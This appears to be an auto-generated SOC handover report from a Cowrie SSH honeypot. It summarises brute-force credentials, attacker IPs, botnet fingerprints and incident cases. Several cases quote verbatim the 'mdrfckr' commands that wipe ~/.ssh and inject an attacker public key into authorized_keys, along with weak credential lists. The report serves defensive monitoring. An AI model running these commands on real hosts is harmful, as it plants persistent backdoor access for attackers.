# 🛡 THIR · SOC Shift Handover Report

| Field | Value |
|---|---|
| **Report Date** | 2026-12-16 |
| **Generated At** | 2026-12-16T20:35:44Z |
| **Shift Time** | 20:35 UTC |
| **Honeypot Status** | ✅ HEALTHY |
| **Source** | Cowrie SSH Honeypot · Oracle Cloud HA · Port 2222 |

---

## 📊 Executive Summary

| Metric | Value |
|---|---|
| Total Sessions Captured | **478** |
| Confirmed Threats | **432** |
| False Positives Filtered | **46** (9.6%) |
| Unique Attacker IPs | **173** |
| Countries of Origin | **46** |
| High Severity Cases | **315** |
| Medium Severity Cases | **0** |
| Low Severity Cases | **163** |
| Malware Samples Analyzed | **9** HIGH · **26** MED · 0 empty upload attempt(s) |

---

## 🔑 Credential Intelligence

| Metric | Value |
|---|---|
| Total Auth Attempts | **604** |
| Unique Credential Pairs | **439** |
| Unique Usernames | **167** |
| Unique Passwords | **326** |
| Successful Auth Pairs | **557** |

**Top Usernames:**

| Username | Attempts |
|---|---|
| `root` | 264 |
| `admin` | 53 |
| `deploy` | 18 |
| `backup` | 11 |
| `debian` | 10 |

**Top Passwords:**

| Password | Attempts |
|---|---|
| `123456` | 31 |
| `123` | 17 |
| `password` | 14 |
| `1234` | 12 |
| `passw0rd` | 11 |

**Top Credential Pairs:**

| Username | Password | Attempts |
|---|---|---|
| `root` | `123456` | 9 |
| `root` | `xc3511` | 6 |
| `pi` | `starfish` | 6 |
| `root` | `12345` | 6 |
| `root` | `---fuck_you----` | 6 |

**⚠️ Successful Auth Pairs (Priority — cross-reference with IR cases):**

| Username | Password | Source IP | Timestamp |
|---|---|---|---|
| `test` | `1qaz@WSX` | `77.239.124.246` | 2026-12-16T04:55:08 |
| `root` | `passw0rd` | `77.239.124.246` | 2026-12-16T04:55:13 |
| `claude` | `12345678` | `77.239.124.246` | 2026-12-16T04:55:19 |
| `root` | `admin@123` | `77.239.124.246` | 2026-12-16T04:55:24 |
| `root` | `777777` | `77.239.124.246` | 2026-12-16T04:55:29 |
| `root` | `11111111` | `77.239.124.246` | 2026-12-16T04:55:34 |
| `user` | `passw0rd` | `77.239.124.246` | 2026-12-16T04:55:40 |
| `root` | `1978` | `77.239.124.246` | 2026-12-16T04:55:45 |
| `testuser` | `test` | `77.239.124.246` | 2026-12-16T04:55:51 |
| `ec2-user` | `123456` | `77.239.124.246` | 2026-12-16T04:55:56 |
| `ftpuser` | `ftpuser` | `77.239.124.246` | 2026-12-16T04:56:01 |
| `claude` | `claude123` | `77.239.124.246` | 2026-12-16T04:56:07 |
| `test` | `abc123` | `77.239.124.246` | 2026-12-16T04:56:12 |
| `recorder` | `recorder` | `77.239.124.246` | 2026-12-16T04:56:18 |
| `arma3server` | `arma3server` | `77.239.124.246` | 2026-12-16T04:56:23 |
| `media` | `rock` | `77.239.124.246` | 2026-12-16T04:56:29 |
| `runner` | `123456` | `77.239.124.246` | 2026-12-16T04:56:35 |
| `user2` | `ZAQ!xsw2` | `77.239.124.246` | 2026-12-16T04:56:40 |
| `debian` | `123` | `77.239.124.246` | 2026-12-16T04:56:47 |
| `odoo18` | `123` | `77.239.124.246` | 2026-12-16T04:56:53 |
_… 537 more successful pair(s) in credentials.json_

---

## 🖥 SSH Fingerprint Intelligence

| Metric | Value |
|---|---|
| Total Sessions Parsed | **478** |
| Sessions with Fingerprint | **25** |
| Unique HASSH Fingerprints | **25** |

**Client Family Distribution:**

| Client Family | Sessions |
|---|---|
| Go SSH scanner | 285 |
| libssh | 28 |
| OpenSSH | 11 |
| Unknown | 4 |
| AsyncSSH (Python) | 2 |

**⚠️ Botnet/Scanner KEX Signatures Detected:**

| HASSH | Signature | Sessions | IPs |
|---|---|---|---|
| `2ec37a7cc8da...` | Mirai/variant | 256 | 6 |
| `f555226df196...` | Mirai/variant | 23 | 20 |
| `16443846184e...` | Generic scanner | 10 | 6 |
| `98f63c4d9c87...` | Generic scanner | 6 | 6 |
| `0a07365cc01f...` | Generic scanner | 4 | 3 |

**Top Fingerprints:**

| HASSH | Client | Sessions | IPs | Botnet Sig |
|---|---|---|---|---|
| `2ec37a7cc8da...` | Go SSH scanner | 256 | 6 | Mirai/variant |
| `f555226df196...` | libssh | 23 | 20 | Mirai/variant |
| `16443846184e...` | Go SSH scanner | 10 | 6 | Generic scanner |
| `98f63c4d9c87...` | Go SSH scanner | 6 | 6 | Generic scanner |
| `0a07365cc01f...` | Go SSH scanner | 4 | 3 | Generic scanner |
| `95420f9d932d...` | OpenSSH | 4 | 4 | — |
| `9052c4ab4164...` | Go SSH scanner | 4 | 4 | Mirai/variant |
| `03a80b21afa8...` | libssh | 4 | 2 | Modern SSH client |

---

## ⚔️ Attack Campaign Intelligence

| Metric | Value |
|---|---|
| Total Command Clusters | **267** |
| Campaign Clusters | **2** |
| Highest Severity | **HIGH** |

**Active Campaigns:**

| Campaign | Severity | Sessions | IPs | TTPs |
|---|---|---|---|---|
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 16 | 16 | `T1021.004, T1078, T1082, T1592` |
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 8 | 6 | `T1021.004, T1078, T1070, T1140` |

**🔴 HIGH · mdrfckr SSH Key Injection**

> Backdoor SSH key injection campaign. Wipes existing authorized_keys and injects attacker public key.

Representative commands:
```
cd ~; chattr -ia .ssh; lockr -ia .ssh
```
```
cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~
```
```
cat /proc/loadavg
```
```
uptime
```
```
cat /proc/uptime
```
Source IPs: `132.226.92.209`, `179.131.8.15`, `179.62.216.38`, `41.77.220.188`, `154.57.216.142`, `212.154.234.9`

**🔴 HIGH · mdrfckr SSH Key Injection**

> Backdoor SSH key injection campaign. Wipes existing authorized_keys and injects attacker public key.

Representative commands:
```
cd ~; chattr -ia .ssh; lockr -ia .ssh
```
```
cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~
```
Source IPs: `91.124.130.54`, `14.103.86.48`, `103.63.108.25`, `216.147.123.116`, `176.124.88.29`, `69.6.221.18`

---

## 🌐 ASN Cluster Intelligence

| Metric | Value |
|---|---|
| Total IPs Analysed | **173** |
| Unique ASNs | **91** |
| High-Risk ASNs | **67** |
| Anon Infrastructure ASNs | **0** |

**Top Attack ASNs:**

| ASN | Provider | IPs | Risk |
|---|---|---|---|
| `AS0` |  | 21 | HIGH |
| `AS398324` | Censys, Inc. | 12 | HIGH |
| `AS63949` | Akamai Connected Cloud | 9 | HIGH |
| `AS14061` | DigitalOcean, LLC | 8 | HIGH |
| `AS8075` | Microsoft Corporation | 6 | HIGH |
| `AS396982` | Google LLC | 5 | LOW |
| `AS47890` | UNMANAGED LTD | 4 | HIGH |
| `AS21859` | Zenlayer Inc | 4 | HIGH |

---

---

## 🚨 Priority Cases — Immediate Attention (312)

> Cases with auth success, command execution, or file downloads.
> Each requires individual review. Never grouped.

### 🔴 HIGH · IR-3eb698c713ad

| Field | Detail |
|---|---|
| **Source IP** | `77.239.124[.]246` |
| **First Seen** | 2026-12-16 04:55 |
| **Last Seen** | 2026-12-16 04:55 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `uname -s -v -n -r -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 04:55:07` | `cowrie.session.connect` |
| `2026-12-16 04:55:07` | `cowrie.client.version` |
| `2026-12-16 04:55:07` | `cowrie.client.kex` |
| `2026-12-16 04:55:08` | `cowrie.login.success` |
| `2026-12-16 04:55:09` | `cowrie.session.params` |
| `2026-12-16 04:55:09` | `cowrie.command.input` |
| `2026-12-16 04:55:09` | `cowrie.log.closed` |
| `2026-12-16 04:55:09` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `77.239.124[.]246` to AbuseIPDB if not already reported
- [ ] Block `77.239.124[.]246` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-81a2e5224ab6

| Field | Detail |
|---|---|
| **Source IP** | `45.198.224[.]192` |
| **First Seen** | 2026-12-16 05:12 |
| **Last Seen** | 2026-12-16 05:12 |
| **Session Duration** | 4s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `echo QZ9$((3+4)), (3+4` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 05:12:18` | `cowrie.session.connect` |
| `2026-12-16 05:12:18` | `cowrie.login.success` |
| `2026-12-16 05:12:19` | `cowrie.session.params` |
| `2026-12-16 05:12:19` | `cowrie.command.input` |
| `2026-12-16 05:12:19` | `cowrie.command.input` |
| `2026-12-16 05:12:23` | `cowrie.log.closed` |
| `2026-12-16 05:12:23` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `45.198.224[.]192` to AbuseIPDB if not already reported
- [ ] Block `45.198.224[.]192` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-121fccbcac01

| Field | Detail |
|---|---|
| **Source IP** | `112.197.2[.]116` |
| **First Seen** | 2026-12-16 05:18 |
| **Last Seen** | 2026-12-16 05:18 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `echo OK` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 05:18:54` | `cowrie.session.connect` |
| `2026-12-16 05:18:54` | `cowrie.client.version` |
| `2026-12-16 05:18:55` | `cowrie.client.kex` |
| `2026-12-16 05:18:55` | `cowrie.login.success` |
| `2026-12-16 05:18:56` | `cowrie.session.params` |
| `2026-12-16 05:18:56` | `cowrie.command.input` |
| `2026-12-16 05:18:57` | `cowrie.log.closed` |
| `2026-12-16 05:18:57` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `112.197.2[.]116` to AbuseIPDB if not already reported
- [ ] Block `112.197.2[.]116` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-bc0084764984

| Field | Detail |
|---|---|
| **Source IP** | `80.94.92[.]234` |
| **First Seen** | 2026-12-16 05:19 |
| **Last Seen** | 2026-12-16 05:19 |
| **Session Duration** | 20s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_77307ce6eb80c5d1fd1a4e2bfc0c83bb_small_control'"'"' '"'"'check_77307ce6eb80c5d1fd1a4e2bfc0c83bb'"'"'', printf '\n%s|%s\n' 'check_77307ce6eb80c5d1fd1a4e2bfc0c83bb_small_control' 'check_77307ce6eb80c5d1fd1a4e2bfc0c83bb', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_77307ce6eb80c5d1fd1a4e2bfc0c83bb_small_math'"'"' "$((603*263+55))"', (603*263+55, printf '\n%s|%s\n' 'check_77307ce6eb80c5d1fd1a4e2bfc0c83bb_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 05:19:12` | `cowrie.session.connect` |
| `2026-12-16 05:19:15` | `cowrie.client.version` |
| `2026-12-16 05:19:15` | `cowrie.client.kex` |
| `2026-12-16 05:19:18` | `cowrie.login.success` |
| `2026-12-16 05:19:21` | `cowrie.client.size` |
| `2026-12-16 05:19:23` | `cowrie.session.params` |
| `2026-12-16 05:19:24` | `cowrie.command.input` |
| `2026-12-16 05:19:24` | `cowrie.command.input` |
| `2026-12-16 05:19:24` | `cowrie.command.input` |
| `2026-12-16 05:19:24` | `cowrie.command.input` |
| `2026-12-16 05:19:24` | `cowrie.command.input` |
| `2026-12-16 05:19:24` | `cowrie.command.input` |
| `2026-12-16 05:19:24` | `cowrie.command.input` |
| `2026-12-16 05:19:24` | `cowrie.command.input` |
| `2026-12-16 05:19:24` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `80.94.92[.]234` to AbuseIPDB if not already reported
- [ ] Block `80.94.92[.]234` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-06dd58822f88

| Field | Detail |
|---|---|
| **Source IP** | `80.94.92[.]234` |
| **First Seen** | 2026-12-16 05:24 |
| **Last Seen** | 2026-12-16 05:24 |
| **Session Duration** | 4s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_d7e4c06d9c446d2808c8780a5387c6f6_small_control'"'"' '"'"'check_d7e4c06d9c446d2808c8780a5387c6f6'"'"'', printf '\n%s|%s\n' 'check_d7e4c06d9c446d2808c8780a5387c6f6_small_control' 'check_d7e4c06d9c446d2808c8780a5387c6f6', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_d7e4c06d9c446d2808c8780a5387c6f6_small_math'"'"' "$((434*703+76))"', (434*703+76, printf '\n%s|%s\n' 'check_d7e4c06d9c446d2808c8780a5387c6f6_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 05:24:47` | `cowrie.session.connect` |
| `2026-12-16 05:24:47` | `cowrie.client.version` |
| `2026-12-16 05:24:47` | `cowrie.client.kex` |
| `2026-12-16 05:24:48` | `cowrie.login.success` |
| `2026-12-16 05:24:49` | `cowrie.client.size` |
| `2026-12-16 05:24:49` | `cowrie.session.params` |
| `2026-12-16 05:24:50` | `cowrie.command.input` |
| `2026-12-16 05:24:50` | `cowrie.command.input` |
| `2026-12-16 05:24:50` | `cowrie.command.input` |
| `2026-12-16 05:24:50` | `cowrie.command.input` |
| `2026-12-16 05:24:50` | `cowrie.command.input` |
| `2026-12-16 05:24:50` | `cowrie.command.input` |
| `2026-12-16 05:24:50` | `cowrie.command.input` |
| `2026-12-16 05:24:50` | `cowrie.command.input` |
| `2026-12-16 05:24:50` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `80.94.92[.]234` to AbuseIPDB if not already reported
- [ ] Block `80.94.92[.]234` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-c709c99925c9

| Field | Detail |
|---|---|
| **Source IP** | `43.157.226[.]233` |
| **First Seen** | 2026-12-16 05:26 |
| **Last Seen** | 2026-12-16 05:26 |
| **Session Duration** | 25s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~, cat /proc/loadavg, uptime, cat /proc/uptime` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1083 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 05:26:28` | `cowrie.session.connect` |
| `2026-12-16 05:26:28` | `cowrie.client.version` |
| `2026-12-16 05:26:31` | `cowrie.client.kex` |
| `2026-12-16 05:26:32` | `cowrie.login.success` |
| `2026-12-16 05:26:33` | `cowrie.session.params` |
| `2026-12-16 05:26:33` | `cowrie.command.input` |
| `2026-12-16 05:26:33` | `cowrie.command.failed` |
| `2026-12-16 05:26:33` | `cowrie.log.closed` |
| `2026-12-16 05:26:34` | `cowrie.session.params` |
| `2026-12-16 05:26:34` | `cowrie.command.input` |
| `2026-12-16 05:26:35` | `cowrie.session.file_download` |
| `2026-12-16 05:26:35` | `cowrie.log.closed` |
| `2026-12-16 05:26:35` | `cowrie.session.params` |
| `2026-12-16 05:26:35` | `cowrie.command.input` |
| `2026-12-16 05:26:36` | `cowrie.log.closed` |
| … | _40 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `43.157.226[.]233` to AbuseIPDB if not already reported
- [ ] Block `43.157.226[.]233` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Run Tool 31 malware analyzer on captured payload(s)
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-ffb6e943964f

| Field | Detail |
|---|---|
| **Source IP** | `172.236.239[.]55` |
| **First Seen** | 2026-12-16 05:30 |
| **Last Seen** | 2026-12-16 05:30 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 13_1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/108.0.0[.]0 Safari/537.36, Accept: */*, Accept-Encoding: gzip` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 05:30:22` | `cowrie.session.connect` |
| `2026-12-16 05:30:22` | `cowrie.login.success` |
| `2026-12-16 05:30:25` | `cowrie.session.params` |
| `2026-12-16 05:30:25` | `cowrie.command.input` |
| `2026-12-16 05:30:25` | `cowrie.command.input` |
| `2026-12-16 05:30:25` | `cowrie.command.failed` |
| `2026-12-16 05:30:25` | `cowrie.command.input` |
| `2026-12-16 05:30:25` | `cowrie.command.failed` |
| `2026-12-16 05:30:25` | `cowrie.command.input` |
| `2026-12-16 05:30:26` | `cowrie.log.closed` |
| `2026-12-16 05:30:26` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `172.236.239[.]55` to AbuseIPDB if not already reported
- [ ] Block `172.236.239[.]55` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-0331a6d6c7ca

| Field | Detail |
|---|---|
| **Source IP** | `80.94.92[.]234` |
| **First Seen** | 2026-12-16 05:38 |
| **Last Seen** | 2026-12-16 05:38 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_ec39b89fd4d552cff067d5fe9e99d7c8_small_control'"'"' '"'"'check_ec39b89fd4d552cff067d5fe9e99d7c8'"'"'', printf '\n%s|%s\n' 'check_ec39b89fd4d552cff067d5fe9e99d7c8_small_control' 'check_ec39b89fd4d552cff067d5fe9e99d7c8', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_ec39b89fd4d552cff067d5fe9e99d7c8_small_math'"'"' "$((654*687+43))"', (654*687+43, printf '\n%s|%s\n' 'check_ec39b89fd4d552cff067d5fe9e99d7c8_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 05:38:41` | `cowrie.session.connect` |
| `2026-12-16 05:38:41` | `cowrie.client.version` |
| `2026-12-16 05:38:41` | `cowrie.client.kex` |
| `2026-12-16 05:38:41` | `cowrie.login.success` |
| `2026-12-16 05:38:42` | `cowrie.client.size` |
| `2026-12-16 05:38:43` | `cowrie.session.params` |
| `2026-12-16 05:38:43` | `cowrie.command.input` |
| `2026-12-16 05:38:43` | `cowrie.command.input` |
| `2026-12-16 05:38:43` | `cowrie.command.input` |
| `2026-12-16 05:38:43` | `cowrie.command.input` |
| `2026-12-16 05:38:43` | `cowrie.command.input` |
| `2026-12-16 05:38:43` | `cowrie.command.input` |
| `2026-12-16 05:38:43` | `cowrie.command.input` |
| `2026-12-16 05:38:43` | `cowrie.command.input` |
| `2026-12-16 05:38:43` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `80.94.92[.]234` to AbuseIPDB if not already reported
- [ ] Block `80.94.92[.]234` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-4bf17c3a4e90

| Field | Detail |
|---|---|
| **Source IP** | `89.218.69[.]66` |
| **First Seen** | 2026-12-16 05:52 |
| **Last Seen** | 2026-12-16 05:53 |
| **Session Duration** | 18s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~, cat /proc/loadavg, uptime, cat /proc/uptime` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1083 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 05:52:46` | `cowrie.session.connect` |
| `2026-12-16 05:52:46` | `cowrie.client.version` |
| `2026-12-16 05:52:46` | `cowrie.client.kex` |
| `2026-12-16 05:52:47` | `cowrie.login.success` |
| `2026-12-16 05:52:47` | `cowrie.session.params` |
| `2026-12-16 05:52:47` | `cowrie.command.input` |
| `2026-12-16 05:52:47` | `cowrie.command.failed` |
| `2026-12-16 05:52:48` | `cowrie.log.closed` |
| `2026-12-16 05:52:49` | `cowrie.session.params` |
| `2026-12-16 05:52:49` | `cowrie.command.input` |
| `2026-12-16 05:52:49` | `cowrie.session.file_download` |
| `2026-12-16 05:52:49` | `cowrie.log.closed` |
| `2026-12-16 05:52:50` | `cowrie.session.params` |
| `2026-12-16 05:52:50` | `cowrie.command.input` |
| `2026-12-16 05:52:50` | `cowrie.log.closed` |
| … | _40 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `89.218.69[.]66` to AbuseIPDB if not already reported
- [ ] Block `89.218.69[.]66` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Run Tool 31 malware analyzer on captured payload(s)
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-6a8479de5673

| Field | Detail |
|---|---|
| **Source IP** | `180.153.91[.]15` |
| **First Seen** | 2026-12-16 06:03 |
| **Last Seen** | 2026-12-16 06:08 |
| **Session Duration** | 301s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh` |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 06:03:18` | `cowrie.session.connect` |
| `2026-12-16 06:03:18` | `cowrie.client.version` |
| `2026-12-16 06:03:18` | `cowrie.client.kex` |
| `2026-12-16 06:03:19` | `cowrie.login.success` |
| `2026-12-16 06:03:21` | `cowrie.session.params` |
| `2026-12-16 06:03:21` | `cowrie.command.input` |
| `2026-12-16 06:03:21` | `cowrie.command.failed` |
| `2026-12-16 06:03:21` | `cowrie.log.closed` |
| `2026-12-16 06:08:19` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `180.153.91[.]15` to AbuseIPDB if not already reported
- [ ] Block `180.153.91[.]15` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-959a5c3df363

| Field | Detail |
|---|---|
| **Source IP** | `41.77.220[.]188` |
| **First Seen** | 2026-12-16 06:41 |
| **Last Seen** | 2026-12-16 06:42 |
| **Session Duration** | 43s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~, cat /proc/loadavg, uptime, cat /proc/uptime` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1083 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 06:41:53` | `cowrie.session.connect` |
| `2026-12-16 06:41:53` | `cowrie.client.version` |
| `2026-12-16 06:41:53` | `cowrie.client.kex` |
| `2026-12-16 06:41:55` | `cowrie.login.success` |
| `2026-12-16 06:41:56` | `cowrie.session.params` |
| `2026-12-16 06:41:56` | `cowrie.command.input` |
| `2026-12-16 06:41:56` | `cowrie.command.failed` |
| `2026-12-16 06:41:57` | `cowrie.log.closed` |
| `2026-12-16 06:41:59` | `cowrie.session.params` |
| `2026-12-16 06:41:59` | `cowrie.command.input` |
| `2026-12-16 06:41:59` | `cowrie.session.file_download` |
| `2026-12-16 06:41:59` | `cowrie.log.closed` |
| `2026-12-16 06:42:01` | `cowrie.session.params` |
| `2026-12-16 06:42:01` | `cowrie.command.input` |
| `2026-12-16 06:42:01` | `cowrie.log.closed` |
| … | _40 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `41.77.220[.]188` to AbuseIPDB if not already reported
- [ ] Block `41.77.220[.]188` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Run Tool 31 malware analyzer on captured payload(s)
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e4683861cea5

| Field | Detail |
|---|---|
| **Source IP** | `5.255.99[.]194` |
| **First Seen** | 2026-12-16 07:15 |
| **Last Seen** | 2026-12-16 07:15 |
| **Session Duration** | 1s |
